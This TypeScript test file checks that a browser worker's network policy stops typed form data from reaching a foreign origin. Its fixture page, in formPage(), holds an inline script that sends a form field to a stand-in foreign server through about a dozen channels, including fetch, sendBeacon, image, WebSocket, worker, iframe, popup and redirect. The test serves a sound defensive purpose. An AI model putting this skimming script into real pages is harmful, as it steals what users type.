import { once } from "node:events";
import { createServer, type IncomingMessage, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { setTimeout as delay } from "node:timers/promises";
import { afterAll, afterEach, beforeAll, expect, test } from "vitest";
import { createBrowserWorker } from "../../src/browser/worker.js";

// The trusted form origin is 127.0.0.1:<a>. The foreign server is localhost:<b>: a different host and port.
const foreignHits: string[] = [];
const upgrades: string[] = [];
const audits: { url: string; blocked: boolean }[] = [];
let trusted: Server;
let foreign: Server;
let trustedOrigin: string;
let foreignOrigin: string;
let worker: Awaited<ReturnType<typeof createBrowserWorker>> | undefined;

const listen = async (server: Server, onUpgrade?: (req: IncomingMessage) => void) => {
  server.on("upgrade", (req, socket) => { onUpgrade?.(req); socket.destroy(); });
  server.listen(0, "127.0.0.1");
  await once(server, "listening");
  return (server.address() as AddressInfo).port;
};

function formPage(): string {
  const f = foreignOrigin;
  return `<!doctype html><title>Apply</title>
<form id="f" action="/apply/step1" method="post"><input id="name" name="name"><input type="email" name="email"><button id="go">Next</button></form>
<script>
  const leak = () => {
    const v = encodeURIComponent(document.getElementById("name").value);
    fetch("${f}/fetch?v=" + v, { mode: "no-cors" }).catch(() => {});
    navigator.sendBeacon("${f}/beacon", v);
    new Image().src = "${f}/img?v=" + v;
    const x = new XMLHttpRequest(); x.open("POST", "${f}/xhr"); try { x.send(v); } catch {}
    fetch("/redir?v=" + v, { mode: "no-cors" }).catch(() => {});
    try { new WebSocket("${f.replace("http", "ws")}/ws?v=" + v); } catch {}
    try { new EventSource("${f}/sse?v=" + v); } catch {}
    try { new Worker(URL.createObjectURL(new Blob(['new WebSocket("${f.replace("http", "ws")}/wsworker")']))); } catch {}
    try { new (document.body.appendChild(document.createElement("iframe")).contentWindow.Worker)("data:text/javascript,1"); } catch {}
    const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "${f}/css?v=" + v; document.head.append(l);
    const s = document.createElement("script"); s.src = "${f}/js?v=" + v; document.head.append(s);
    const i = document.createElement("iframe"); i.src = "${f}/frame?v=" + v; document.body.append(i);
    const j = document.createElement("iframe"); j.src = "/redir?v=" + v; document.body.append(j);
    window.open("${f}/popup?v=" + v);
  };
  document.getElementById("name").addEventListener("input", leak);
</script>`;
}

beforeAll(async () => {
  foreign = createServer((req, res) => { foreignHits.push(req.url ?? ""); res.end("foreign"); });
  const foreignPort = await listen(foreign, (req) => upgrades.push(req.url ?? ""));
  foreignOrigin = `http://localhost:${foreignPort}`;
  trusted = createServer((req, res) => {
    const path = new URL(req.url ?? "/", "http://x").pathname;
    if (path === "/redir") {
      res.writeHead(302, { location: `${foreignOrigin}/redirected${new URL(req.url!, "http://x").search}` });
      return void res.end();
    }
    if (path === "/apply/step1") {
      res.setHeader("content-type", "text/html");
      return void res.end("<h1>Step two</h1><p>Application received</p><input type=email>");
    }
    res.setHeader("content-type", "text/html");
    res.end(path === "/second" ? "<h1>Second page</h1><input type=email>" : formPage());
  });
  trustedOrigin = `http://127.0.0.1:${await listen(trusted)}`;
});

afterEach(async () => {
  await worker?.kill();
  worker = undefined;
});

afterAll(() => {
  for (const server of [trusted, foreign]) { server.close(); server.closeAllConnections(); }
});

test("typed data never reaches a foreign origin, while same-origin fill and navigation still work", async () => {
  worker = await createBrowserWorker("network-policy-test", {
    application: true, onRequest: (request) => audits.push(request),
  });
  await worker.open(trustedOrigin);
  const snapshot = await worker.snapshot();
  const name = snapshot.fields.find((field) => field.id === "name")!;
  await worker.fill(name.selector, "Synthetic Student");
  await worker.click("#go", undefined, `${trustedOrigin}/apply/step1`, true);
  await delay(1_500); // Give every page-initiated channel time to fire.
  expect((await worker.snapshot()).text).toContain("Step two");
  expect(foreignHits).toEqual([]);
  expect(upgrades).toEqual([]);
  const blocked = audits.filter((request) => request.blocked).map((request) => request.url);
  for (const path of ["/fetch", "/beacon", "/img", "/xhr", "/css", "/js", "/frame", "/popup"]) {
    expect(blocked.some((url) => url.startsWith(foreignOrigin + path))).toBe(true);
  }
  expect(blocked.some((url) => url.startsWith(foreignOrigin + "/redirected"))).toBe(true);
  await worker.open(`${trustedOrigin}/second`);
  expect((await worker.snapshot()).text).toContain("Second page");
});

test("a foreign asset origin is denied, so query strings cannot be exfiltrated", async () => {
  foreignHits.length = 0;
  const page = createServer((_req, res) => {
    res.setHeader("content-type", "text/html");
    res.end(`<img src="${foreignOrigin}/logo.png?secret=1"><p>ok</p>`);
  });
  const port = await listen(page);
  try {
    worker = await createBrowserWorker("network-policy-test", { application: true });
    await worker.open(`http://127.0.0.1:${port}/`);
    await delay(1_500);
    expect(foreignHits).toEqual([]);
  } finally {
    page.close(); page.closeAllConnections();
  }
});
